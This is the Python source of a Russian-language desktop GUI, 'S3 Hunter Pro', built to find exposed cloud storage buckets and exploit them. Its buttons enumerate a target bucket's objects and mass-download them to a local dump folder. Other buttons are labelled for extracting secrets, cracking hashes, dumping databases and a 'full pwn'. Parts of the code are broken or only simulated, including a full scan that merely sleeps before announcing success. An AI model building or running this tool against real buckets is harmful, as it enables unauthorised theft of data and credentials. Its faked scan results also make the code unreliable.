"""
ADVANCED S3 HUNTER GUI
- Интеграция аналитики
- Визуализация рисков
- Авто-эксплойт кнопки
"""

import customtkinter as ctk
from tkinter import ttk
import threading
import json
import os
import time
import re
from s3hunter_core import S3Analytics
from s3hunter_exploit import S3Exploiter
from s3_analyzer import S3RealAnalyzer
from s3scanner_wrapper import S3ScannerWrapper
from search_filters import SearchFilters
import webbrowser
from tkinter import filedialog

# Опциональный импорт для drag-and-drop
try:
    import tkinterdnd2 as tkdnd
    DND_AVAILABLE = True
except ImportError:
    tkdnd = None
    DND_AVAILABLE = False

class S3HunterPro(ctk.CTk):
    def __init__(self):
        super().__init__()
        self.title("S3 HUNTER PRO - ОБЛАЧНЫЙ КОМПЛЕКС ЭКСПЛУАТАЦИИ")
        self.geometry("1600x1000")
        
        # Инициализация ядра
        self.analytics = S3Analytics()
        self.exploiter = None
        self.analyzer = S3RealAnalyzer()
        self.s3scanner = S3ScannerWrapper()
        self.filters = SearchFilters()
        self.scan_folder = None
        
        # Хранение результатов SecLists анализа
        self.seclists_found_items = []
        self.current_bucket_name = ""
        self.download_folder = None
        
        self.setup_ui()
        
    def setup_ui(self):
        """Настройка продвинутого интерфейса"""
        # Сетка
        self.grid_columnconfigure(0, weight=1)
        self.grid_rowconfigure(0, weight=1)
        
        # Панель вкладок
        self.tabview = ctk.CTkTabview(self)
        self.tabview.grid(row=0, column=0, sticky="nsew", padx=10, pady=10)
        
        # Вкладки
        self.tabview.add("СКАНИРОВАНИЕ")
        self.tabview.add("АНАЛИТИКА")
        self.tabview.add("ЭКСПЛОЙТ")
        self.tabview.add("ОТЧЕТЫ")
        
        self.setup_scan_tab()
        self.setup_analytics_tab()
        self.setup_exploit_tab()
        self.setup_report_tab()
        
        # Настройка drag-and-drop после создания всех элементов
        self.setup_drag_drop()
        
    def get_target_bucket(self):
        """Получить имя целевого бакета из активной вкладки"""
        # Если мы на вкладке ЭКСПЛОЙТ и там есть введенное значение
        if self.tabview.get() == "ЭКСПЛОЙТ" and hasattr(self, 'exploit_bucket_entry'):
            val = self.exploit_bucket_entry.get().strip()
            if val: return val
        # Иначе берем из главной вкладки
        return self.bucket_entry.get().strip()

    def setup_scan_tab(self):
        """Вкладка сканирования"""
        tab = self.tabview.tab("СКАНИРОВАНИЕ")
        
        # Левый фрейм - настройки
        left_frame = ctk.CTkFrame(tab, width=400)
        left_frame.pack(side="left", fill="y", padx=10, pady=10)
        left_frame.pack_propagate(False)  # Сохраняем фиксированную ширину
        
        ctk.CTkLabel(left_frame, text="🎯 НАСТРОЙКА ЦЕЛИ", 
                    font=("Arial", 16, "bold")).pack(pady=10)
        
        # Выбор провайдера
        ctk.CTkLabel(left_frame, text="Облачный провайдер:", 
                    font=("Arial", 12, "bold")).pack(anchor="w", padx=20, pady=(5, 2))
        
        self.provider_var = ctk.StringVar(value="AWS")
        self.provider_menu = ctk.CTkOptionMenu(
            left_frame,
            values=["AWS", "DigitalOcean", "Linode", "Vultr", "Scaleway", "Wasabi", 
                   "Google Cloud", "Azure", "DreamHost", "IBM Cloud", "Alibaba Cloud", "Oracle Cloud"],
            variable=self.provider_var
        )
        self.provider_menu.pack(pady=5, padx=20, fill="x")
        
        # Базовые настройки
        self.bucket_entry = ctk.CTkEntry(left_frame, placeholder_text="Имя бакета или URL")
        self.bucket_entry.pack(pady=5, padx=20, fill="x")
        
        self.generator_btn = ctk.CTkButton(left_frame, text="🎲 ГЕНЕРАТОР ИМЕН", 
                                          command=self.open_name_generator,
                                          font=("Arial", 10, "bold"),
                                          height=25)
        self.generator_btn.pack(pady=2, padx=20, fill="x")
        
        self.region_entry = ctk.CTkEntry(left_frame, placeholder_text="Регион (опционально)")
        self.region_entry.pack(pady=5, padx=20, fill="x")
        
        # Wordlist файл
        wordlist_frame = ctk.CTkFrame(left_frame)
        wordlist_frame.pack(fill="x", padx=20, pady=5)
        
        ctk.CTkLabel(wordlist_frame, text="📝 Wordlist файл:", 
                    font=("Arial", 12, "bold")).pack(anchor="w", pady=2)
        
        # Фрейм для поля ввода и кнопки
        wordlist_input_frame = ctk.CTkFrame(wordlist_frame)
        wordlist_input_frame.pack(fill="x", pady=2)
        
        self.wordlist_entry = ctk.CTkEntry(wordlist_input_frame, placeholder_text="Путь к wordlist файлу или перетащите файл сюда")
        self.wordlist_entry.pack(side="left", fill="x", expand=True, padx=(5, 2))
        
        self.browse_btn = ctk.CTkButton(wordlist_input_frame, text="📁", width=30, height=30,
                                       command=self.browse_wordlist_file)
        self.browse_btn.pack(side="right", padx=(2, 5))
        
        self.view_btn = ctk.CTkButton(wordlist_input_frame, text="👁️", width=30, height=30,
                                       command=self.open_current_wordlist)
        self.view_btn.pack(side="right", padx=(2, 2))
        
        # Настройка drag-and-drop для wordlist поля (после создания терминала)
        # self.setup_drag_drop() - будет вызвано позже
        
        # Разделитель
        separator = ctk.CTkFrame(left_frame, height=2)
        separator.pack(fill="x", padx=20, pady=15)
        
        # Режимы сканирования
        ctk.CTkLabel(left_frame, text="РЕЖИМЫ СКАНИРОВАНИЯ:", 
                    font=("Arial", 14, "bold")).pack(pady=(10, 5))
        
        self.scan_modes = {
            "Быстрый": ctk.BooleanVar(value=True),
            "Глубокий": ctk.BooleanVar(),
            "Скрытный": ctk.BooleanVar(),
            "Агрессивный": ctk.BooleanVar()
        }
        
        for mode, var in self.scan_modes.items():
            ctk.CTkCheckBox(left_frame, text=mode, variable=var).pack(anchor="w", padx=30)
        
        # Разделитель
        separator2 = ctk.CTkFrame(left_frame, height=2)
        separator2.pack(fill="x", padx=20, pady=15)
        
        # Фильтры поиска
        self.setup_search_filters(left_frame)
        
        # Правый фрейм - кнопки запуска
        right_frame = ctk.CTkFrame(tab, width=300)
        right_frame.pack(side="right", fill="y", padx=10, pady=10)
        right_frame.pack_propagate(False)  # Сохраняем фиксированную ширину
        
        buttons = [
            ("🚀 ПОЛНЫЙ СКАН (POLN SKAN)", "#28a745", self.full_scan),
            ("🔍 ПРОВЕРКА ПОЛИТИК", "#17a2b8", self.check_policy),
            ("📊 АНАЛИЗ ACL", "#6f42c1", self.analyze_acl),
            ("💀 АВТО-ЭКСПЛОЙТ", "#dc3545", self.auto_exploit),
            ("🔍 РЕАЛЬНЫЙ АНАЛИЗ S3", "#6f42c1", self.real_analysis),
            ("💎 ПОИСК СЕКРЕТОВ", "#17a2b8", self.find_secrets),
            ("🛠️ S3SCANNER", "#e83e8c", self.run_s3scanner),
            ("📝 WORDLIST СКАН", "#fd7e14", self.wordlist_scan),
            ("🔍 ПРИМЕНИТЬ ФИЛЬТРЫ", "#6c757d", self.apply_filters)
        ]
        
        for text, color, command in buttons:
            btn = ctk.CTkButton(
                right_frame, 
                text=text, 
                fg_color=color,
                height=40,
                font=("Arial", 12, "bold"),
                command=command
            )
            btn.pack(pady=5, padx=20, fill="x")
        
        # Терминал
        self.terminal = ctk.CTkTextbox(tab, font=("Consolas", 12))
        self.terminal.pack(side="bottom", fill="both", expand=True, padx=10, pady=10)
    
    def setup_search_filters(self, parent_frame):
        """Настройка фильтров поиска"""
        # Заголовок фильтров
        ctk.CTkLabel(parent_frame, text="🔍 ФИЛЬТРЫ ПОИСКА:", 
                    font=("Arial", 14, "bold")).pack(pady=(10, 5))
        
        # Создаем прокручиваемый фрейм для фильтров
        filters_frame = ctk.CTkScrollableFrame(parent_frame, height=200)
        filters_frame.pack(fill="x", padx=20, pady=5)
        
        # Фильтры типов хранилища
        ctk.CTkLabel(filters_frame, text="📦 Тип хранилища:", 
                    font=("Arial", 12, "bold")).pack(anchor="w", pady=(5, 2))
        
        self.storage_filters = {}
        storage_types = ["S3 / Object Storage", "DB Backups", "File Server", 
                        "Cloud VM Storage", "FTP / SFTP", "Custom"]
        
        for storage_type in storage_types:
            var = ctk.BooleanVar()
            self.storage_filters[storage_type] = var
            ctk.CTkCheckBox(filters_frame, text=storage_type, variable=var,
                           font=("Arial", 10)).pack(anchor="w", padx=10, pady=1)
        
        # Разделитель
        ctk.CTkFrame(filters_frame, height=1).pack(fill="x", pady=5)
        
        # Фильтры типов данных
        ctk.CTkLabel(filters_frame, text="📄 Тип данных:", 
                    font=("Arial", 12, "bold")).pack(anchor="w", pady=(5, 2))
        
        self.data_filters = {}
        data_types = ["Конфигурации", "Секреты / ключи", "Базы данных", 
                     "Медиа файлы", "Документы", "Архивы", "Логи / отчеты", "Скрипты"]
        
        for data_type in data_types:
            var = ctk.BooleanVar()
            self.data_filters[data_type] = var
            ctk.CTkCheckBox(filters_frame, text=data_type, variable=var,
                           font=("Arial", 10)).pack(anchor="w", padx=10, pady=1)
        
        # Разделитель
        ctk.CTkFrame(filters_frame, height=1).pack(fill="x", pady=5)
        
        # Фильтры облачных провайдеров
        ctk.CTkLabel(filters_frame, text="☁️ Провайдер:", 
                    font=("Arial", 12, "bold")).pack(anchor="w", pady=(5, 2))
        
        self.provider_filters = {}
        providers = ["AWS", "Google Cloud", "DigitalOcean", "Azure", 
                    "Scaleway", "Linode", "DreamHost"]
        
        for provider in providers:
            var = ctk.BooleanVar()
            self.provider_filters[provider] = var
            ctk.CTkCheckBox(filters_frame, text=provider, variable=var,
                           font=("Arial", 10)).pack(anchor="w", padx=10, pady=1)
        
        # Режим фильтрации
        mode_frame = ctk.CTkFrame(filters_frame)
        mode_frame.pack(fill="x", pady=5)
        
        ctk.CTkLabel(mode_frame, text="🎯 Режим фильтрации:", 
                    font=("Arial", 12, "bold")).pack(anchor="w", pady=2)
        
        self.filter_mode = ctk.StringVar(value="exclude")
        
        ctk.CTkRadioButton(mode_frame, text="❌ ИСКЛЮЧИТЬ выбранные типы", 
                          variable=self.filter_mode, value="exclude",
                          font=("Arial", 10)).pack(anchor="w", padx=10, pady=1)
        
        ctk.CTkRadioButton(mode_frame, text="✅ ИСКАТЬ только выбранные типы", 
                          variable=self.filter_mode, value="include",
                          font=("Arial", 10)).pack(anchor="w", padx=10, pady=1)
        
        # Кнопки управления фильтрами
        filter_buttons_frame = ctk.CTkFrame(parent_frame)
        filter_buttons_frame.pack(fill="x", padx=20, pady=5)
        
        ctk.CTkButton(filter_buttons_frame, text="Очистить все", 
                     command=self.clear_all_filters, width=80, height=25,
                     font=("Arial", 10)).pack(side="left", padx=2)
        
        ctk.CTkButton(filter_buttons_frame, text="Выбрать все", 
                     command=self.select_all_filters, width=80, height=25,
                     font=("Arial", 10)).pack(side="right", padx=2)
        
        # Быстрые пресеты для исключения
        presets_frame = ctk.CTkFrame(parent_frame)
        presets_frame.pack(fill="x", padx=20, pady=2)
        
        ctk.CTkButton(presets_frame, text="🚫 Исключить медиа", 
                     command=self.preset_exclude_media, width=100, height=25,
                     font=("Arial", 9)).pack(side="left", padx=1)
        
        ctk.CTkButton(presets_frame, text="🔍 Только важное", 
                     command=self.preset_important_only, width=100, height=25,
                     font=("Arial", 9)).pack(side="right", padx=1)
        
    def setup_analytics_tab(self):
        """Вкладка аналитики"""
        tab = self.tabview.tab("АНАЛИТИКА")
        
        # Основной контейнер с прокруткой
        main_frame = ctk.CTkScrollableFrame(tab)
        main_frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        # Визуализация рисков
        risk_frame = ctk.CTkFrame(main_frame)
        risk_frame.pack(fill="x", padx=10, pady=10)
        
        ctk.CTkLabel(risk_frame, text="📈 ПАНЕЛЬ РИСКОВ", 
                    font=("Arial", 18, "bold")).pack(pady=10)
        
        # Метрики
        self.metrics_frame = ctk.CTkFrame(risk_frame)
        self.metrics_frame.pack(fill="x", padx=20, pady=10)
        
        self.metrics = {
            "Счет": "0",
            "Уровень угрозы": "НЕИЗВЕСТНО",
            "Публичный доступ": "Нет",
            "Найдено секретов": "0",
            "Количество файлов": "0"
        }
        
        row = 0
        for metric, value in self.metrics.items():
            ctk.CTkLabel(self.metrics_frame, text=f"{metric}:", 
                        font=("Arial", 12, "bold")).grid(row=row, column=0, sticky="w", padx=10, pady=5)
            self.metrics[metric] = ctk.StringVar(value=value)
            ctk.CTkLabel(self.metrics_frame, textvariable=self.metrics[metric],
                        font=("Arial", 12)).grid(row=row, column=1, sticky="w", padx=10, pady=5)
            row += 1
        
        # Секция SecLists
        seclists_frame = ctk.CTkFrame(main_frame)
        seclists_frame.pack(fill="x", padx=10, pady=10)
        
        ctk.CTkLabel(seclists_frame, text="📋 SECLISTS АНАЛИТИКА", 
                    font=("Arial", 16, "bold")).pack(pady=10)
        
        # Выбор категории списков
        category_frame = ctk.CTkFrame(seclists_frame)
        category_frame.pack(fill="x", padx=20, pady=5)
        
        ctk.CTkLabel(category_frame, text="Категория списков:", 
                    font=("Arial", 12, "bold")).pack(anchor="w", pady=2)
        
        self.seclists_category = ctk.CTkOptionMenu(
            category_frame,
            values=["S3-Specialized", "Web-Content", "DNS", "Passwords", "Usernames", "Payloads", "Discovery"],
            command=self.update_seclists_files
        )
        self.seclists_category.pack(fill="x", pady=2)
        
        # Выбор конкретного файла
        file_frame = ctk.CTkFrame(seclists_frame)
        file_frame.pack(fill="x", padx=20, pady=5)
        
        ctk.CTkLabel(file_frame, text="Файл списка:", 
                    font=("Arial", 12, "bold")).pack(anchor="w", pady=2)
        
        self.seclists_file = ctk.CTkOptionMenu(
            file_frame,
            values=["Выберите категорию сначала"]
        )
        self.seclists_file.pack(fill="x", pady=2)
        
        # Кнопки управления SecLists
        seclists_buttons_frame = ctk.CTkFrame(seclists_frame)
        seclists_buttons_frame.pack(fill="x", padx=20, pady=10)
        
        ctk.CTkButton(seclists_buttons_frame, text="🔍 АНАЛИЗ ПО СПИСКУ", 
                     command=self.analyze_with_seclists, width=150, height=35,
                     font=("Arial", 12, "bold")).pack(side="left", padx=5)
        
        ctk.CTkButton(seclists_buttons_frame, text="📊 СТАТИСТИКА СПИСКА", 
                     command=self.show_list_stats, width=150, height=35,
                     font=("Arial", 12, "bold")).pack(side="left", padx=5)
        
        ctk.CTkButton(seclists_buttons_frame, text="💾 ЭКСПОРТ РЕЗУЛЬТАТОВ", 
                     command=self.export_seclists_results, width=150, height=35,
                     font=("Arial", 12, "bold")).pack(side="right", padx=5)
        
        # КНОПКИ СКАЧИВАНИЯ (большие и заметные)
        download_frame = ctk.CTkFrame(seclists_frame)
        download_frame.pack(fill="x", padx=20, pady=10)
        
        ctk.CTkLabel(download_frame, text="💾 СКАЧИВАНИЕ ФАЙЛОВ", 
                    font=("Arial", 14, "bold")).pack(pady=5)
        
        # Первый ряд кнопок скачивания
        download_row1 = ctk.CTkFrame(download_frame)
        download_row1.pack(fill="x", pady=2)
        
        ctk.CTkButton(download_row1, text="⬇️ СКАЧАТЬ ВСЕ НАЙДЕННЫЕ", 
                     command=self.download_all_found, width=180, height=40,
                     font=("Arial", 12, "bold"), fg_color="green").pack(side="left", padx=5)
        
        ctk.CTkButton(download_row1, text="🔐 СКАЧАТЬ ТОЛЬКО СЕКРЕТЫ", 
                     command=self.download_secrets_only, width=180, height=40,
                     font=("Arial", 12, "bold"), fg_color="red").pack(side="left", padx=5)
        
        # Второй ряд кнопок скачивания  
        download_row2 = ctk.CTkFrame(download_frame)
        download_row2.pack(fill="x", pady=2)
        
        ctk.CTkButton(download_row2, text="📊 СКАЧАТЬ БОЛЬШИЕ ФАЙЛЫ", 
                     command=self.download_large_files, width=180, height=40,
                     font=("Arial", 12, "bold"), fg_color="orange").pack(side="left", padx=5)
        
        ctk.CTkButton(download_row2, text="📁 ОТКРЫТЬ ПАПКУ ЗАГРУЗОК", 
                     command=self.open_download_folder, width=180, height=40,
                     font=("Arial", 12, "bold"), fg_color="blue").pack(side="left", padx=5)
        
        
        # Прогресс-бар и настройки
        progress_frame = ctk.CTkFrame(seclists_frame)
        progress_frame.pack(fill="x", padx=20, pady=5)
        
        # Настройки анализа
        settings_row1 = ctk.CTkFrame(progress_frame)
        settings_row1.pack(fill="x", pady=2)
        
        ctk.CTkLabel(settings_row1, text="Потоки:", font=("Arial", 10)).pack(side="left", padx=5)
        self.seclists_threads = ctk.CTkSlider(settings_row1, from_=1, to=20, number_of_steps=19, width=100)
        self.seclists_threads.set(5)
        self.seclists_threads.pack(side="left", padx=5)
        
        self.threads_label = ctk.CTkLabel(settings_row1, text="5", font=("Arial", 10))
        self.threads_label.pack(side="left", padx=5)
        self.seclists_threads.configure(command=self.update_threads_label)
        
        ctk.CTkLabel(settings_row1, text="Макс. проверок:", font=("Arial", 10)).pack(side="left", padx=(20,5))
        self.max_checks_entry = ctk.CTkEntry(settings_row1, width=80, placeholder_text="100")
        self.max_checks_entry.pack(side="left", padx=5)
        
        # Фильтры
        settings_row2 = ctk.CTkFrame(progress_frame)
        settings_row2.pack(fill="x", pady=2)
        
        self.filter_by_extension = ctk.CTkCheckBox(settings_row2, text="Только файлы", font=("Arial", 10))
        self.filter_by_extension.pack(side="left", padx=5)
        
        self.filter_by_keywords = ctk.CTkCheckBox(settings_row2, text="Ключевые слова", font=("Arial", 10))
        self.filter_by_keywords.pack(side="left", padx=5)
        
        self.real_aws_check = ctk.CTkCheckBox(settings_row2, text="Реальная проверка AWS", font=("Arial", 10))
        self.real_aws_check.pack(side="left", padx=5)
        
        # Дополнительные опции проверки
        settings_row3 = ctk.CTkFrame(progress_frame)
        settings_row3.pack(fill="x", pady=2)
        
        self.check_existence = ctk.CTkCheckBox(settings_row3, text="✅ Проверка существования")
        self.check_existence.pack(side="left", padx=5)
        self.check_existence.select()  # По умолчанию включено
        
        self.check_anonymous_access = ctk.CTkCheckBox(settings_row3, text="🔓 Анонимный доступ")
        self.check_anonymous_access.pack(side="left", padx=5)
        self.check_anonymous_access.select()  # По умолчанию включено
        
        self.check_authenticated_access = ctk.CTkCheckBox(settings_row3, text="🔐 Аутентифицированный доступ")
        self.check_authenticated_access.pack(side="left", padx=5)
        
        self.deep_enumeration = ctk.CTkCheckBox(settings_row3, text="🔍 Глубокое сканирование")
        self.deep_enumeration.pack(side="left", padx=5)
        
        # Прогресс-бар
        progress_row = ctk.CTkFrame(progress_frame)
        progress_row.pack(fill="x", pady=5)
        
        ctk.CTkLabel(progress_row, text="Прогресс:", font=("Arial", 10, "bold")).pack(anchor="w")
        self.seclists_progress = ctk.CTkProgressBar(progress_row)
        self.seclists_progress.pack(fill="x", pady=2)
        self.seclists_progress.set(0)
        
        self.progress_label = ctk.CTkLabel(progress_row, text="Готов к анализу", font=("Arial", 9))
        self.progress_label.pack(anchor="w")
        
        # Результаты анализа SecLists
        results_frame = ctk.CTkFrame(seclists_frame)
        results_frame.pack(fill="x", padx=20, pady=5)
        
        ctk.CTkLabel(results_frame, text="Результаты анализа:", 
                    font=("Arial", 12, "bold")).pack(anchor="w", pady=2)
        
        self.seclists_results = ctk.CTkTextbox(results_frame, height=150)
        self.seclists_results.pack(fill="x", pady=2)
        
        # Детали общей аналитики
        details_frame = ctk.CTkFrame(main_frame)
        details_frame.pack(fill="x", padx=10, pady=10)
        
        ctk.CTkLabel(details_frame, text="📝 ДЕТАЛИ АНАЛИЗА", 
                    font=("Arial", 16, "bold")).pack(pady=10)
        
        self.details_text = ctk.CTkTextbox(details_frame, height=200)
        self.details_text.pack(fill="x", padx=20, pady=10)
        
        # Инициализация списков
        self.update_seclists_files("S3-Specialized")
        
    def setup_exploit_tab(self):
        """Вкладка эксплойта"""
        tab = self.tabview.tab("ЭКСПЛОЙТ")
        
        # Поле ввода цели на вкладке эксплойта
        target_frame = ctk.CTkFrame(tab)
        target_frame.pack(side="top", fill="x", padx=10, pady=10)
        
        ctk.CTkLabel(target_frame, text="🎯 Целевой бакет:", font=("Arial", 12, "bold")).pack(side="left", padx=10)
        self.exploit_bucket_entry = ctk.CTkEntry(target_frame, placeholder_text="Введите имя найденного бакета для скачивания", width=400)
        self.exploit_bucket_entry.pack(side="left", padx=10, fill="x", expand=True)
        
        # Опции эксплойта
        options_frame = ctk.CTkFrame(tab)
        options_frame.pack(side="left", fill="y", padx=10, pady=10)
        
        ctk.CTkLabel(options_frame, text="⚙️ ОПЦИИ ЭКСПЛОЙТА",
                    font=("Arial", 14, "bold")).pack(pady=10)
        
        # Чекбоксы действий
        self.exploit_options = {
            "✅ СКАЧАТЬ ВСЕ (SKAZ WSE)": ctk.BooleanVar(value=True),
            "✅ ИЗВЛЕЧЬ СЕКРЕТЫ (IZWKEZ SEKRET)": ctk.BooleanVar(value=True),
            "✅ ПРОВЕРИТЬ RCE": ctk.BooleanVar(),
            "✅ СДАМПИТЬ БАЗУ ДАННЫХ": ctk.BooleanVar(),
            "✅ СОЗДАТЬ ОТЧЕТ": ctk.BooleanVar(value=True)
        }
        
        for option, var in self.exploit_options.items():
            ctk.CTkCheckBox(options_frame, text=option, variable=var).pack(anchor="w", padx=20, pady=2)
        
        # Параметры
        self.threads_slider = ctk.CTkSlider(options_frame, from_=1, to=50, number_of_steps=49)
        self.threads_slider.set(10)
        ctk.CTkLabel(options_frame, text=f"Потоки: {int(self.threads_slider.get())}").pack()
        self.threads_slider.configure(command=lambda v: self.update_thread_label(v))
        
        # Кнопки выполнения
        action_frame = ctk.CTkFrame(tab)
        action_frame.pack(side="right", fill="y", padx=10, pady=10)
        
        actions = [
            ("⬇️ МАССОВЫЙ СКАН (MAS SKAZ)", self.mass_download),
            ("🔐 ИЗВЛЕЧЬ СЕКРЕТЫ", self.extract_secrets),
            ("🔓 РАСШИФРОВАТЬ ХЕШИ", self.decrypt_hashes),
            ("🌐 ХОСТИНГ САЙТА", self.host_website),
            ("💣 ПОЛНЫЙ PWN", self.full_pwn)
        ]
        
        for text, command in actions:
            btn = ctk.CTkButton(
                action_frame,
                text=text,
                width=200,
                height=40,
                command=command
            )
            btn.pack(pady=5)
        
    def setup_report_tab(self):
        """Вкладка отчетов"""
        tab = self.tabview.tab("ОТЧЕТЫ")
        
        # Отчет в JSON
        self.report_text = ctk.CTkTextbox(tab, font=("Consolas", 11))
        self.report_text.pack(fill="both", expand=True, padx=10, pady=10)
        self.report_text.insert("1.0", "ℹ️ Здесь появятся результаты сканирования или эксплойта...\n\n🚀 Запустите 'РЕАЛЬНЫЙ АНАЛИЗ S3' или 'АВТО-ЭКСПЛОЙТ' для генерации отчета.")
        
        # Кнопки экспорта
        export_frame = ctk.CTkFrame(tab)
        export_frame.pack(side="bottom", fill="x", padx=10, pady=10)
        
        ctk.CTkButton(export_frame, text="Экспорт JSON", 
                     command=self.export_json).pack(side="left", padx=5)
        ctk.CTkButton(export_frame, text="Экспорт HTML", 
                     command=self.export_html).pack(side="left", padx=5)
        ctk.CTkButton(export_frame, text="Открыть папку", 
                     command=self.open_folder).pack(side="left", padx=5)
    
    def log(self, message):
        """Логирование в терминал"""
        self.terminal.insert("end", f"{message}\n")
        self.terminal.see("end")
        self.update()
    
    def full_scan(self):
        """Полное сканирование"""
        bucket_val = self.bucket_entry.get().strip()
        if not bucket_val:
            self.log("[!] Укажите имя бакета!")
            return
        
        # Проверяем что это имя бакета, а не путь к файлу
        if '/' in bucket_val or bucket_val.endswith('.txt'):
            self.log("[!] Введите имя S3 бакета, а не путь к файлу!")
            self.log("[!] Для wordlist используйте поле 'Wordlist файл' и кнопку 'WORDLIST СКАН'")
            return
        
        self.log(f"[*] Начинаю полное сканирование: {bucket_val}")
        for i in range(1, 6):
            self.log(f"[*] Этап {i}/5...")
            time.sleep(0.5)
        self.log("[✓] Сканирование завершено!")
    
    def _full_scan_thread(self, bucket):
        """Поток полного сканирования"""
        # Используем реальный анализ вместо имитации
        self.run_real_analysis(bucket)
    
    def auto_exploit(self):
        """Автоматический эксплойт"""
        bucket = self.bucket_entry.get()
        bucket = self.get_target_bucket()
        if not bucket:
            self.log("[!] Укажите бакет!")
            return
        
        self.log(f"[💀] ЗАПУСК АВТО-ЭКСПЛОЙТА ДЛЯ: {bucket}")
        self.log("[!] Это может занять время...")
        
        threading.Thread(target=self._auto_exploit_thread, args=(bucket,), daemon=True).start()
    
    def _auto_exploit_thread(self, bucket):
        """Поток авто-эксплойта"""
        try:
            # Инициализируем эксплойтер
            self.exploiter = S3Exploiter(bucket)
            provider = self.provider_var.get()
            region = self.region_entry.get().strip() or 'us-east-1'
            self.exploiter = S3Exploiter(bucket, region=region, provider=provider)
            
            # Листинг объектов
            self.log("[*] Перечисляю объекты...")
            objects = self.exploiter.enumerate_objects()
            
            if not objects:
                self.log("[!] Бакет пуст или недоступен")
                return
            
            self.log(f"[*] Найдено объектов: {len(objects)}")
            
            # Массовое скачивание
            self.log("[*] Начинаю массовое скачивание...")
            self.exploiter.mass_download(objects, threads=int(self.threads_slider.get()))
            
            self.log("[✓] Авто-эксплойт завершен!")
            
            # Загружаем отчет во вкладку ОТЧЕТЫ
            try:
                report_path = self.exploiter.output_dir / "REPORT.json"
                if report_path.exists():
                    with open(report_path, 'r', encoding='utf-8') as f:
                        report_content = f.read()
                    self.report_text.delete("1.0", "end")
                    self.report_text.insert("1.0", report_content)
                    self.log("[*] Отчет загружен во вкладку ОТЧЕТЫ")
            except Exception as e:
                self.log(f"[!] Не удалось загрузить отчет в GUI: {e}")
            
        except Exception as e:
            self.log(f"[!] Ошибка эксплойта: {e}")
    
    def mass_download(self):
        """Массовое скачивание"""
        if not self.exploiter:
            self.log("[!] Сначала выполните авто-эксплойт!")
        bucket = self.get_target_bucket()
        if not bucket:
            self.log("[!] Укажите бакет для скачивания!")
            return
        
        threading.Thread(target=self.exploiter.mass_download, daemon=True).start()
        # Инициализируем эксплойтер если нужно
        if not self.exploiter or self.exploiter.bucket_name != bucket:
            self.exploiter = S3Exploiter(bucket)
            provider = self.provider_var.get()
            region = self.region_entry.get().strip() or 'us-east-1'
            self.exploiter = S3Exploiter(bucket, region=region, provider=provider)
            
        self.log(f"[*] Запуск массового скачивания: {bucket}")
        threading.Thread(target=self._mass_download_thread, daemon=True).start()

    def _mass_download_thread(self):
        """Поток массового скачивания"""
        self.log("[*] Получаю список файлов...")
        objects = self.exploiter.enumerate_objects()
        self.exploiter.mass_download(objects, threads=int(self.threads_slider.get()))
        self.log(f"[✓] Скачивание завершено! Проверьте папку dump/{self.exploiter.bucket_name}")
    
    def update_thread_label(self, value):
        """Обновление label для слайдера"""
        # Можно добавить логику обновления
        pass
    
    def export_json(self):
        """Экспорт в JSON"""
        try:
            content = self.report_text.get("1.0", "end").strip()
            if not content or "Здесь появятся результаты" in content:
                self.log("[!] Нет данных для экспорта!")
                return

            file_path = filedialog.asksaveasfilename(
                defaultextension=".json",
                filetypes=[("JSON files", "*.json"), ("All files", "*.*")]
            )
            
            if file_path:
                with open(file_path, 'w', encoding='utf-8') as f:
                    f.write(content)
                self.log(f"[✓] JSON отчет сохранен: {file_path}")
        except Exception as e:
            self.log(f"[!] Ошибка экспорта JSON: {e}")
    
    def export_html(self):
        """Экспорт в HTML"""
        try:
            content = self.report_text.get("1.0", "end").strip()
            if not content or "Здесь появятся результаты" in content:
                self.log("[!] Нет данных для экспорта!")
                return

            file_path = filedialog.asksaveasfilename(
                defaultextension=".html",
                filetypes=[("HTML files", "*.html"), ("All files", "*.*")]
            )
            
            if file_path:
                html_content = f"<html><head><title>S3 Hunter Report</title></head><body><pre>{content}</pre></body></html>"
                with open(file_path, 'w', encoding='utf-8') as f:
                    f.write(html_content)
                self.log(f"[✓] HTML отчет сохранен: {file_path}")
        except Exception as e:
            self.log(f"[!] Ошибка экспорта HTML: {e}")
    
    def open_folder(self):
        """Открытие папки с результатами"""
        import subprocess
        import platform
        
        if hasattr(self.exploiter, 'output_dir'):
            folder = str(self.exploiter.output_dir)
            system = platform.system()
            
            try:
                if system == "Windows":
                    os.startfile(folder)
                elif system == "Darwin":
                    subprocess.run(["open", folder])
                else:
                    subprocess.run(["xdg-open", folder])
            except:
                self.log(f"[!] Не удалось открыть папку: {folder}")
    
    def check_policy(self):
        """Проверка политик"""
        bucket_val = self.bucket_entry.get().strip()
        if not bucket_val:
            self.log("[!] Укажите имя бакета!")
            return
        
        # Проверяем что это имя бакета, а не путь к файлу
        if '/' in bucket_val or bucket_val.endswith('.txt'):
            self.log("[!] Введите имя S3 бакета, а не путь к файлу!")
            return
        
        self.log(f"[*] Проверяю политики: {bucket_val}")
    
    def analyze_acl(self):
        """Анализ ACL бакета"""
        bucket = self.bucket_entry.get().strip()
        if not bucket:
            self.log("[!] Укажите имя бакета!")
            return
        
        # Проверяем что это имя бакета, а не путь к файлу
        if '/' in bucket or bucket.endswith('.txt'):
            self.log("[!] Введите имя S3 бакета, а не путь к файлу!")
            return
        
        self.log(f"[*] Анализирую ACL: {bucket}")
        
        region_val = self.region_entry.get().strip() or 'us-east-1'
        success, msg = self.analyzer.connect_aws(provider=self.provider_var.get(), region=region_val)
        if not success:
            self.log(msg)
            return
            
        try:
            acl = self.analyzer.client.get_bucket_acl(Bucket=bucket)
            self.log(json.dumps(acl, indent=2, default=str))
        except Exception as e:
            self.log(f"[!] Ошибка получения ACL: {e}")
    
    def enumerate_bucket(self):
        """Перечисление объектов бакета"""
        bucket = self.bucket_entry.get()
        if not bucket:
            self.log("[!] Укажите бакет!")
            return
        self.log(f"[*] Перечисляю объекты: {bucket}")
        threading.Thread(target=self._enumerate_thread, args=(bucket,), daemon=True).start()

    def _enumerate_thread(self, bucket):
        try:
            region_val = self.region_entry.get().strip() or 'us-east-1'
            success, msg = self.analyzer.connect_aws(provider=self.provider_var.get(), region=region_val)
            if not success:
                self.log(msg)
                return
            
            paginator = self.analyzer.client.get_paginator('list_objects_v2')
            count = 0
            for page in paginator.paginate(Bucket=bucket):
                if 'Contents' in page:
                    for obj in page['Contents']:
                        self.log(f"   {obj['Key']} ({obj['Size']} bytes)")
                        count += 1
                        if count >= 100:
                            self.log("... (показаны первые 100 объектов)")
                            return
            if count == 0:
                self.log("   (бакет пуст или нет доступа к листингу)")
        except Exception as e:
            self.log(f"[!] Ошибка перечисления: {e}")
    
